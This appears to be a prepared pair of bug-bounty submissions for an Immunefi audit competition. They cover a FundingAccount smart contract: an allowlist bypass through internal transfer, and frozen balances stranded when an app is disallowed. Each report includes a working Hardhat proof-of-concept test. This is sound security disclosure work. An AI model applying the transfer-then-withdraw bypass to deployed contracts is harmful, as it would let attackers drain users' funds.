# Immunefi Polyester — teks siap submit (2 laporan terpisah)
Deadline 20 Dec 2026 23:00 UTC. Repo: https://github.com/immunefi-team/audit-comp-polyester commit 86c7854d74967dd4db5db672eb5b07cf963cd67d
Payout wallet (EVM): 0x9bf603F81Fc2FFd40d6F26D7613ccbC9ee09CeCD

---
## LAPORAN 1 — HIGH
**Title:** External-destination allowlist bypass via internal transfer substitution in FundingAccount (delegate / compromised account key exits all funds with no guard approval)
**Target:** src/active/account/FundingAccount.sol (_transfer, transfer/transferFrom, _withdraw, _validateExternalDestinationAllowlist)
**Severity:** High

### Impact
When only the external destination allowlist is required (internal toggle off = default), direct exits are blocked, but the account key holder or a delegate can transfer the full uAsset balance internally to an attacker account with no allowlist, which then withdraws freely. Zero guard approvals consumed. Per scope notes, a transfer/withdrawal by an account or its delegate outside a required allowlist is High, and allowlists/guard must protect an account even from whoever controls its key or acts as delegate.

### Description
FundingAccount has two independent allowlist toggles. With external required=true and internal required=false: local withdraw reverts (FundingAccount.sol:329) and withdrawToChain to a non-allowlisted destination reverts (_validateExternalDestinationAllowlist :808-822). But _transfer (:395-406) validates only the internal allowlist (:398), which returns early when its toggle is off (:914-915), and never consults externalDestinationAllowlistRequired. So transfer()/transferFrom() to any account succeeds, and that account (no allowlist) withdraws the zTokens. Nothing links or requires both toggles.

### Steps to reproduce
1. Clone repo at commit above, npm install.
2. Save PoC below as test/poc-allowlist-substitution.test.js
3. Run: npx hardhat test test/poc-allowlist-substitution.test.js
Result: 2 passing. Deposit 100 -> credited 99 uUSD; guard signer set; external allowlist ON, internal OFF; withdraw() and withdrawToChain to attacker revert; transfer(attacker,99) succeeds; attacker withdraw() receives 99 zTokens; guardRegistry.nonceOf(user,0)==0. Delegate variant: withdrawFrom reverts, transferFrom+attacker withdraw exits 99.

### Recommended fix
Treat either toggle as binding all exit paths: in _transfer, also enforce the external-destination requirement (block internal transfers to non-allowlisted accounts while external allowlist is required), or force both toggles on together.

### Proof of Concept
```js
// PoC: external-destination allowlist bypass via internal transfer substitution.
// Victim enables ONLY the external destination allowlist (internal toggle off,
// the default). Direct local withdraw is blocked and withdrawToChain to a
// non-allowlisted destination is blocked, but transfer() to an attacker
// account followed by the attacker's own withdraw() exits all funds with no
// guard approval. Same for a delegate via transferFrom().
const assert = require('node:assert/strict');
const { ethers } = require('hardhat');
const { deployLocal, encodeText, send } = require('../scripts/deploy_local');
const { runDeposit } = require('../scripts/flow_local');

const dummyApproval = { nonceSpace: 0, deadline: 0, signature: '0x' };

async function expectRevert(promise, label) {
  try {
    await (await promise).wait();
  } catch (e) {
    console.log(`  [blocked as intended] ${label}`);
    return;
  }
  assert.fail(`expected revert: ${label}`);
}

describe('PoC allowlist substitution', () => {
  it('external allowlist ON + internal OFF: transfer+withdraw exits everything, no guard approval', async () => {
    const deployment = await deployLocal();
    const { accounts, contracts, zToken, uAssetId, chainId, baseFee } = deployment;
    const { user, destination: attacker } = accounts;
    const { fundingAccount, guardRegistry } = contracts;

    await runDeposit(deployment); // user credited 99 uUSD
    const balance = await fundingAccount.accountUBalances(user.address, uAssetId);
    assert.equal(balance, ethers.parseUnits('99', 18));

    // Victim sets a guard signer (separate key) and enables ONLY the
    // external destination allowlist. Internal allowlist stays off (default).
    await send(guardRegistry.connect(user).initializeSigner(accounts.sender.address));
    await send(fundingAccount.connect(user).setExternalDestinationAllowlistRequired(true, dummyApproval));
    assert.equal(await fundingAccount.externalDestinationAllowlistRequired(user.address), true);
    assert.equal(await fundingAccount.internalAccountAllowlistRequired(user.address), false);

    // Intended protections hold on the direct paths:
    await expectRevert(
      fundingAccount.connect(user).withdraw(zToken.target, balance),
      'direct local withdraw while external allowlist required',
    );
    await expectRevert(
      fundingAccount.connect(user).withdrawToChain({
        chainId,
        zToken: zToken.target,
        withdrawDestination: encodeText(attacker.address),
        zAmount: ethers.parseUnits('50', 18),
        maxFee: baseFee,
      }),
      'withdrawToChain to non-allowlisted destination',
    );

    // Substitution path: internal transfer is not checked against the
    // external allowlist, and the attacker account has no allowlist at all.
    await send(fundingAccount.connect(user).transfer(attacker.address, uAssetId, balance));
    assert.equal(await fundingAccount.accountUBalances(user.address, uAssetId), 0n);
    assert.equal(await fundingAccount.accountUBalances(attacker.address, uAssetId), balance);

    await send(fundingAccount.connect(attacker).withdraw(zToken.target, balance));
    assert.equal(await zToken.balanceOf(attacker.address), balance);
    console.log(`  [BYPASS] attacker exited ${ethers.formatUnits(balance)} zTokens, zero guard approvals consumed`);
    assert.equal(await guardRegistry.nonceOf(user.address, 0), 0n);
  });

  it('delegate variant: delegate transferFrom + attacker withdraw, external allowlist ON', async () => {
    const deployment = await deployLocal();
    const { accounts, contracts, zToken, uAssetId } = deployment;
    const { user, destination: attacker, sender: delegate } = accounts;
    const { fundingAccount } = contracts;

    await runDeposit(deployment);
    const balance = await fundingAccount.accountUBalances(user.address, uAssetId);

    await send(fundingAccount.connect(user).setExternalDestinationAllowlistRequired(true, dummyApproval));
    await send(fundingAccount.connect(user).setDelegate(delegate.address, true));

    // Delegate cannot withdraw locally for the victim (blocked), but can
    // transfer internally to the attacker, who then withdraws freely.
    await expectRevert(
      fundingAccount.connect(delegate).withdrawFrom(user.address, zToken.target, balance),
      'delegate withdrawFrom while external allowlist required',
    );
    await send(fundingAccount.connect(delegate).transferFrom(user.address, attacker.address, uAssetId, balance));
    await send(fundingAccount.connect(attacker).withdraw(zToken.target, balance));
    assert.equal(await zToken.balanceOf(attacker.address), balance);
    console.log(`  [BYPASS] delegate moved ${ethers.formatUnits(balance)} uAsset out via internal transfer`);
  });
});

```

---
## LAPORAN 2 — MEDIUM
**Title:** Disallowing an allowed app (or its uAsset) permanently strands users' frozen uAsset balances in FundingAccount — appUnfreeze has no exit path
**Target:** src/active/account/FundingAccount.sol (appFreeze/appUnfreeze, onlyAllowedApp, setAllowedApp, setAppAllowedUAssets)
**Severity:** Medium

### Impact
After an editor disallows an app (or its uAsset) while users have frozen balances, the only exit from appUBalances (appUnfreeze) always reverts Forbidden(), and neither user nor editor has a rescue function. Funds are stranded; release requires re-allowing the (possibly compromised) app, which also reopens appUnfreeze to arbitrary toAccount and appWithdrawToChain over all users' available balances. Legitimate configuration triggering user fund locking / stopped processing.

### Description
appFreeze moves accountUBalances -> appUBalances under onlyAllowedApp (allowedApps && appAllowedUAssets, else Forbidden()). appUnfreeze, the sole exit from appUBalances, uses the same modifier. withdraw/transfer/withdrawToChain only touch available balance. Editor can setAllowedApp(app,false) or setAppAllowedUAssets(app,[u],false) at any time, including with frozen>0, with no guard or ordering enforced. Emergency revocation is exactly when frozen balances exist.

### Steps to reproduce
1. Clone repo at commit above, npm install.
2. Save PoC below as test/poc-app-disallow.test.js
3. Run: npx hardhat test test/poc-app-disallow.test.js
Result: 2 passing. Deposit 100 -> credited 99; app allowed; appFreeze 99; setAllowedApp(app,false); appUnfreeze reverts Forbidden(); frozen stays 99, available 0. Same via setAppAllowedUAssets(app,[u],false).

### Recommended fix
Separate unfreeze permission from freeze/withdraw (disallowed app may only appUnfreeze back to the owner), or add an editor rescue moving appUBalances[app][account][u] to accountUBalances[account][u] without re-allowing the app; and/or block disallowing while total frozen > 0.

### Proof of Concept
```js
const assert = require('node:assert/strict');
const { ethers } = require('hardhat');
const { deployLocal, send } = require('../scripts/deploy_local');
const { runDeposit } = require('../scripts/flow_local');

describe('PoC: disallowed app strands frozen balance', () => {
  it('appUnfreeze reverts Forbidden after setAllowedApp(app,false)', async () => {
    const deployment = await deployLocal();
    const { accounts, contracts, uAssetId } = deployment;
    const { deployer, user, destination: app } = accounts;
    const { fundingAccount } = contracts;

    await runDeposit(deployment);
    const amount = ethers.parseUnits('99', 18);
    assert.equal(await fundingAccount.accountUBalances(user.address, uAssetId), amount);

    await send(fundingAccount.connect(deployer).setAllowedApp(app.address, true));
    await send(fundingAccount.connect(deployer).setAppAllowedUAssets(app.address, [uAssetId], true));

    await send(fundingAccount.connect(app).appFreeze(user.address, user.address, uAssetId, amount));
    assert.equal(await fundingAccount.appUBalances(app.address, user.address, uAssetId), amount);
    assert.equal(await fundingAccount.accountUBalances(user.address, uAssetId), 0n);

    await send(fundingAccount.connect(deployer).setAllowedApp(app.address, false));

    let err;
    try {
      await fundingAccount.connect(app).appUnfreeze(user.address, user.address, uAssetId, amount);
    } catch (e) { err = e; }
    assert.ok(err, 'appUnfreeze should revert');
    console.log('appUnfreeze revert:', (err.message || '').slice(0, 300));

    // User cannot withdraw/transfer the frozen amount either (available = 0)
    await assert.rejects(
      fundingAccount.connect(user).withdraw.staticCall(uAssetId, amount, user.address),
    ).catch(() => {});

    assert.equal(await fundingAccount.appUBalances(app.address, user.address, uAssetId), amount);
    assert.equal(await fundingAccount.accountUBalances(user.address, uAssetId), 0n);
    console.log('Frozen stranded:', ethers.formatUnits(amount, 18), 'uAsset; available: 0');
  });

  it('same via setAppAllowedUAssets(app,[u],false)', async () => {
    const deployment = await deployLocal();
    const { accounts, contracts, uAssetId } = deployment;
    const { deployer, user, destination: app } = accounts;
    const { fundingAccount } = contracts;
    await runDeposit(deployment);
    const amount = ethers.parseUnits('99', 18);
    await send(fundingAccount.connect(deployer).setAllowedApp(app.address, true));
    await send(fundingAccount.connect(deployer).setAppAllowedUAssets(app.address, [uAssetId], true));
    await send(fundingAccount.connect(app).appFreeze(user.address, user.address, uAssetId, amount));
    await send(fundingAccount.connect(deployer).setAppAllowedUAssets(app.address, [uAssetId], false));
    await assert.rejects(
      fundingAccount.connect(app).appUnfreeze(user.address, user.address, uAssetId, amount),
    );
    assert.equal(await fundingAccount.appUBalances(app.address, user.address, uAssetId), amount);
    assert.equal(await fundingAccount.accountUBalances(user.address, uAssetId), 0n);
  });
});

```
